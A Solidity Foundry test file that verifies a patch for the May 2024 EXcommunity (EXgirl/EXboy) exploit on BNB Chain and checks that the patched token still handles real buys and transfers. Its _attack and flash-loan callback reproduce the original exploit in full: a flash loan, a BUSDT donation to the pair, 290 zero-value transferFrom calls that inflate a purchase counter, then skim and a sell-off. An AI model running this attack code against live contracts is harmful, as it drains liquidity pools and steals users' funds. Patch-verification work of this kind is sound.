// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the EXcommunity (EXgirl / EXboy, May 2024) exploit.
//
// The fix (patch/fix.diff): EXgirl._update enters the "buy" branch only when
// `value > 0`, so a zero-value transferFrom(pair, _, 0) (which needs no allowance)
// can no longer credit the pair's donated balance-vs-reserve drift to
// purchasedAmount. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/contracts/EXgirl.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-05-EXcommunity_exp --match-path test/EXcommunity_patch.sol -vv

interface IEXgirl is IERC20 {
    function purchasedAmount() external view returns (uint256);
}

interface IBoyPrice is IERC20 {
    function getPrice() external view returns (uint256);
}

/// Same helper as in test/EXcommunity_exp.sol: one EXboy buy() per block per helper.
contract PatchMoney {
    IERC20 boy = IERC20(payable(0xdf4895Cd8247284Ae3a7b3E28cf6c03113fADa5f));

    function buy() public payable {
        address(boy).call{value: msg.value, gas: 20_000_000_000}("");
    }

    function send() public {
        boy.transfer(address(msg.sender), boy.balanceOf(address(this)));
    }

    fallback() external payable {}
}

contract EXcommunityPatchTest is Test {
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    Uni_Pair_V3 constant Pool = Uni_Pair_V3(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
    Uni_Pair_V2 constant Pair = Uni_Pair_V2(0x74f5FE81F67FA30A679d3547f7F9B97a2dd46BA5);
    Uni_Router_V2 constant Router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IERC20 constant BUSDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IEXgirl constant Girl = IEXgirl(0xb1de93DAe1CDdF429eEc9DB30b78759d17495758);
    IBoyPrice constant boy = IBoyPrice(0xdf4895Cd8247284Ae3a7b3E28cf6c03113fADa5f);

    string constant PATCHED_RUNTIME = "patch/runtime/0xb1de93dae1cddf429eec9db30b78759d17495758.hex";
    // EXboy the original attacker accumulated with 10 x 3 BNB buys (also the amount the
    // Playground pre-seeds and sells).
    uint256 constant BOY_SOLD = 25_380_992_089_360_281_325_724;

    uint256 purchasedBeforeLoop;
    uint256 purchasedAfterLoop;

    function _poolBusdt() internal view returns (uint256 r0) {
        (r0,,) = Pair.getReserves(); // token0 = BUSDT
    }

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_123_756);
        vm.label(address(Girl), "EXgirl");
        vm.label(address(boy), "EXboy");
        vm.label(address(Pair), "EXgirl/BUSDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(Girl), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---- the DeFiHackLabs attack (test/EXcommunity_exp.sol), unchanged ------------------

    function _attack() internal returns (int256 bnbDelta) {
        uint256 before = address(this).balance;
        Pool.flash(address(this), 400_000 ether, 0, "0x123");
        bnbDelta = int256(address(this).balance) - int256(before);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        _swap(address(BUSDT), address(Girl), 1 ether);
        address[] memory helpers = new address[](10);
        for (uint256 i = 0; i < 10; i++) {
            helpers[i] = address(new PatchMoney{salt: bytes32(i)}());
        }
        for (uint256 i = 0; i < helpers.length; i++) {
            helpers[i].call{value: 3 ether}(abi.encodeWithSignature("buy()"));
            vm.roll(block.number + 1);
            helpers[i].call(abi.encodeWithSignature("send()"));
        }
        BUSDT.transfer(address(Pair), 399_000 ether);
        purchasedBeforeLoop = Girl.purchasedAmount();
        for (uint256 j = 0; j < 290; j++) {
            Girl.transferFrom(address(Pair), address(this), 0);
        }
        purchasedAfterLoop = Girl.purchasedAmount();
        Pair.skim(address(this));
        Girl.transfer(address(this), 1_000_000);
        boy.transfer(address(boy), BOY_SOLD);
        WBNB.deposit{value: 0.4 ether}();
        _swap(address(WBNB), address(BUSDT), 0.4 ether);
        BUSDT.transfer(msg.sender, 400_000 ether + fee0);
    }

    function _swap(address a, address b, uint256 amount) internal {
        IERC20(a).approve(address(Router), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    receive() external payable {}

    // ---- tests ---------------------------------------------------------------------------

    /// Control: on the original EXgirl the 290 zero-value transfers inflate purchasedAmount
    /// and the attacker nets ~32.9 BNB.
    function test_vulnerable_exploitProfits() public {
        uint256 poolBefore = _poolBusdt();
        int256 delta = _attack();
        emit log_named_decimal_uint("vulnerable: purchasedAmount before loop", purchasedBeforeLoop, 18);
        emit log_named_decimal_uint("vulnerable: purchasedAmount after loop", purchasedAfterLoop, 18);
        emit log_named_decimal_int("vulnerable: attacker BNB delta", delta, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSDT reserve before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSDT reserve after", _poolBusdt(), 18);
        assertEq(purchasedAfterLoop - purchasedBeforeLoop, 290 * 399_000 ether, "each zero-value call credits the drift");
        assertGt(delta, 30 ether, "vulnerable EXgirl: attacker profits ~32.9 BNB");
        assertLt(_poolBusdt() * 2, poolBefore, "vulnerable EXgirl: the dump sweeps over half the pool's BUSDT");
    }

    /// The patched EXgirl: the same attack credits nothing and loses the attacker BNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = _poolBusdt();
        int256 delta = _attack();
        emit log_named_decimal_uint("patched: purchasedAmount before loop", purchasedBeforeLoop, 18);
        emit log_named_decimal_uint("patched: purchasedAmount after loop", purchasedAfterLoop, 18);
        emit log_named_decimal_int("patched: attacker BNB delta", delta, 18);
        emit log_named_decimal_uint("patched: pool BUSDT reserve before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool BUSDT reserve after", _poolBusdt(), 18);
        assertEq(purchasedAfterLoop, purchasedBeforeLoop, "zero-value transfers must not credit purchasedAmount");
        assertLt(delta, 0, "attacker must not profit");
        // The only EXgirl sold is the normal rebalance of the ~3,208 BUSDT of real prior buys.
        assertGt(_poolBusdt() * 100, poolBefore * 95, "the pool keeps at least 95% of its BUSDT");
    }

    /// The patch keeps the rebalancer working: a real buy through the router credits exactly
    /// the BUSDT paid, and the next plain transfer runs _distribute() and resets the counter.
    function test_patched_realBuyStillCountsAndDistributes() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(BUSDT), alice, 1_000 ether);

        uint256 before = Girl.purchasedAmount();
        vm.startPrank(alice);
        BUSDT.approve(address(Router), 1_000 ether);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(Girl);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000 ether, 0, path, alice, block.timestamp);
        vm.stopPrank();

        uint256 bought = Girl.balanceOf(alice);
        emit log_named_decimal_uint("patched: EXgirl bought for 1,000 BUSDT", bought, 18);
        emit log_named_decimal_uint("patched: purchasedAmount credited", Girl.purchasedAmount() - before, 18);
        assertGt(bought, 0, "the buy delivers EXgirl");
        assertEq(Girl.purchasedAmount() - before, 1_000 ether, "a real buy is credited with the BUSDT paid");

        vm.prank(alice);
        Girl.transfer(bob, bought / 10);
        assertGt(Girl.balanceOf(bob), 0, "plain transfers still work");
        assertEq(Girl.purchasedAmount(), 1, "the plain transfer ran _distribute() and reset the counter");
    }

    /// What the one-line guard does NOT change: the buy branch still measures
    /// balanceOf(pair) - reserve0, so BUSDT donated before a real swap is still credited
    /// (once, on that swap). But the swap's closing sync() folds the donation into reserve0,
    /// so the pool keeps it and skim() can no longer hand it back: inflating the counter now
    /// costs the full amount credited instead of being free and repeatable.
    function test_patched_donationBeforeSwapIsCreditedButKept() public {
        _applyPatch();
        address donor = makeAddr("donor");
        deal(address(BUSDT), donor, 399_001 ether);

        uint256 before = Girl.purchasedAmount();
        vm.startPrank(donor);
        BUSDT.transfer(address(Pair), 399_000 ether); // donation, no sync
        BUSDT.approve(address(Router), 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(Girl);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, donor, block.timestamp);
        vm.stopPrank();

        uint256 credited = Girl.purchasedAmount() - before;
        emit log_named_decimal_uint("patched: purchasedAmount credited by donation + 1 BUSDT swap", credited, 18);
        emit log_named_decimal_uint("patched: EXgirl the swap paid out", Girl.balanceOf(donor), 18);
        assertEq(credited, 399_001 ether, "the balance-minus-reserve measure still counts a pre-swap donation");
        assertEq(BUSDT.balanceOf(address(Pair)), _poolBusdt(), "the swap synced: nothing left to skim");

        // A second real swap with no new donation credits only its own input.
        deal(address(BUSDT), donor, 1 ether);
        vm.startPrank(donor);
        BUSDT.approve(address(Router), 1 ether);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, donor, block.timestamp);
        vm.stopPrank();
        assertEq(Girl.purchasedAmount() - before, 399_002 ether, "the same donation is not credited again");
    }

    /// Reference for the Playground's Patched mode: the Playground pre-seeds the exploit with
    /// BOY_SOLD EXboy for free (instead of the 30 BNB of buys). With no attack at all, selling
    /// that seed at the fork block already returns this much BNB.
    function test_patched_playgroundSeedValue() public {
        _applyPatch();
        address seller = makeAddr("seller");
        deal(address(boy), seller, BOY_SOLD);
        uint256 before = seller.balance;
        vm.prank(seller);
        boy.transfer(address(boy), BOY_SOLD);
        emit log_named_decimal_uint("no attack: BNB from selling the seeded EXboy", seller.balance - before, 18);
        assertGt(seller.balance, before);
    }
}
